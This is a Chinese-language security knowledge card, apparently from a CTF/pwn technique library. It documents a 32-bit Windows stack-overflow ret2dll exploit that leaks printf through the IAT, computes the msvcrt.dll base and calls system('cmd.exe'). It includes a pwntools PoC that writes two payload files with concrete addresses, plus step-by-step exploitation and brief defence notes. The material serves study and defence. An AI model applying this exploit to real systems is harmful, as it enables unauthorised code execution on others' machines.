---
id: binary-pwn-stack-win32-ret2dll-iat-msvcrt-system-cmd
title: Windows 32 位栈溢出 ret2dll：IAT 泄露 printf 真实地址算 msvcrt.dll 基址，system("cmd.exe") getshell
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-stack-overflow-iat-leak-ret2dll-msvcrt
aliases:
- ret2dll
- Windows ret2libc
- msvcrt.dll ret2dll
- IAT 泄露
- 导入地址数组
- printf IAT leak
- PE32 栈溢出利用
tags:
- windows
- pwn
- stack-overflow
- ret2dll
- iat
- msvcrt
- aslr-bypass
- 32bit
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V796
  verified_at: '2026-11-15T03:13:55+08:00'
  notes: 已对照原文与全部7张图核对：ch73 反汇编（fopen/read 长度取 ftell 不限长、fclose(v11) 需写回 FILE* 原值）、IAT 概念与 idata 中 __imp_printf（图04）、_printf thunk jmp ds:__imp_printf（图05）、两段 payload 的 printf@plt=0x402974/printf_got=0x406200/v11=0x75E2D660 及 dll_base=printf_addr-0x10105670、system+0x10105A70、cmd+0x1010D158（图06/07）均与原文一致；原文未给版本信息，affected_versions 保持空；PoC 未执行，DLL 偏移需按目标机 msvcrt.dll 重算（卡内已注明）。dedup：与 Win64 GS/ASLR ntdll ret2dll 卡架构、保护与泄露原语均不同，new 理由成立。
---

## 一句话结论

32 位 Windows 栈溢出程序自身没有 `system` 等重要函数时，可按 ret2libc 思路做 ret2dll：用程序已有的 `printf` 调用与 IAT（导入地址数组）泄露 `printf` 在 `msvcrt.dll` 中的真实地址，减去该 DLL 内固定偏移得到基址，再按同 DLL 内偏移算出 `system` 与 `"cmd.exe"` 字符串地址，构造 `system("cmd.exe")` 的第二段 payload 拿 shell。

## 原理

- **IAT 是什么**：Windows 没有 Linux 的 PLT/GOT 名称，但 PE 用导入地址数组（Import Address Table，IAT）保存外部符号的运行时地址。`.idata` 段中每项在加载时由动态链接器写成对应 DLL 函数的真实地址；程序里的 `printf` 调用经 `.text` 中的 thunk `jmp ds:__imp_printf` 跳到 IAT 表项。
- **泄露真实地址**：把溢出后的返回地址覆盖成 `printf` 的 thunk（`printf@plt` 的等价物），并把参数设为 `printf` 的 IAT 表项地址，就会输出该表项内容——即 `printf` 在 `msvcrt.dll` 中的真实地址。借用程序自身调用按 cdecl 传参，栈上需要一个假返回地址占位。
- **算 DLL 基址**：同一 DLL 映像中，函数相对基址的偏移（RVA）在该 DLL 文件里固定。`dll_base = printf_addr - printf_offset`；再 `system_addr = dll_base + system_offset`、`cmd_addr = dll_base + "cmd.exe".offset`。
- **第二段 payload**：按 cdecl 调用约定布置 `padding + 被破坏的局部变量原值 + system_addr + 假返回地址 + cmd_addr`，调用 `system("cmd.exe")` 启动交互式命令行。
- **本例的特殊点**：溢出函数在返回前还要使用一个存放在栈上的 `FILE*`（`fclose(v11)`），直接覆盖会先崩溃。因此先让程序打印该指针（`File pointer: %p`）或调试读取其值，覆盖时把原值原样写回。
- **局限**：DLL 函数偏移和系统/DLL 版本强相关，必须用目标机器实际加载的 CRT DLL 计算；ASLR 开启时依赖一次地址泄露；GS/SafeSEH 等保护会改变可行性。

## 触发条件

- Windows 32 位 PE 程序存在栈溢出（如 `read` 的长度来自文件大小、未校验缓冲区上限）。
- 程序自身不含 `system`/后门，但导入了 CRT 函数（如 `printf`）且 IAT 可读。
- 能获得至少一次地址泄露（程序打印指针，或借助 `printf` 输出 IAT 内容）；ASLR 关闭时地址固定更简单。
- 目标可加载 `msvcrt.dll`/`ucrtbase.dll` 等 CRT DLL，且能调用 `system` 启动 `cmd.exe`。

## 利用步骤

1. 逆向确认溢出点、缓冲区到返回地址的偏移（本例 `0x14 + 4`），确认程序无 `system`。
2. 记录溢出会破坏的局部变量（本例 `FILE* v11`），通过程序输出或调试取得其值。
3. 第一段 payload：`padding（写回 v11 原值） + printf@plt + 假返回地址 + printf_IAT 地址`；运行后从输出读取 `printf` 真实地址。
4. 在目标机器的 CRT DLL 中查 `printf`、`system`、`"cmd.exe"` 的偏移，计算 `dll_base` 与两个运行时地址。
5. 第二段 payload：`padding（写回 v11 原值） + system_addr + 假返回地址 + cmd_addr`；运行程序加载该文件即得到 `cmd.exe` shell。
6. shell 退出后程序后续流程可能崩溃，属预期现象。

## PoC

```python
from pwn import *  # 或使用 winpwn

printf_plt = 0x402974
printf_iat = 0x406200
v11        = 0x75E2D660   # 程序打印的 File pointer，需按目标实测

# 第一段：调用 printf(printf_iat) 输出 printf 真实地址
p1  = p32(v11) * 2053      # 填充并写回被覆盖的局部变量
p1 += p32(0xdeadbeef)      # 覆盖保存值
p1 += p32(printf_plt)
p1 += p32(0x004016E3)      # 假返回地址
p1 += p32(printf_iat)
open('p2', 'wb').write(p1)

# 第二段：system("cmd.exe")
printf_addr = 0x75D35670          # 上一步泄露
dll_base    = printf_addr - 0x10105670
system_addr = dll_base + 0x10105A70
cmd_addr    = dll_base + 0x1010D158

p2  = p32(v11) * 2053
p2 += p32(0xdeadbeef)
p2 += p32(system_addr)
p2 += p32(0x004016E3)
p2 += p32(cmd_addr)
open('p3', 'wb').write(p2)
```

偏移量与地址来自特定环境，实际利用必须以目标机器加载的 `msvcrt.dll` 重新计算；`msvcrt.dll` 路径在不同系统可能位于 `SysWOW64` 或转译目录。未在目标环境执行验证。

## 变体与关联

- **与 Win64 ret2dll 对比**：[[binary-pwn-stack-win64-gs-aslr-leak-ntdll-ret2dll]] 针对 x64 + GS + ASLR，用 `puts` 越界泄露 StackCookie/返回地址、ntdll gadget 构造 ROP、ucrtbase `system`；本卡是 x86 无 GS 场景，用 `printf` IAT 直接泄露、cdecl 直调 `msvcrt` 的 `system`，利用原语与环境不同。
- **思路平行**：32 位 Linux ret2libc 的 GOT 泄露见 [[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]；IAT ≈ GOT、DLL ≈ libc。
- 若目标开启 GS，需要先泄露或伪造 StackCookie；若 IAT 不可读，可改用其他导出/导入解析原语或信息泄露点。

## 检测与防御

- 程序侧：使用安全函数并校验读入长度，启用 `/GS`、ASLR、CFG、SafeSEH；消除栈溢出根因。
- 运行侧：监控进程异常崩溃与栈破坏、被利用进程异常拉起 `cmd.exe` 子进程、从文档目录读取特制文件触发 shell 的行为。
- 该手法常见于本地/CTF 场景，防御重点是二进制加固与输入长度校验。
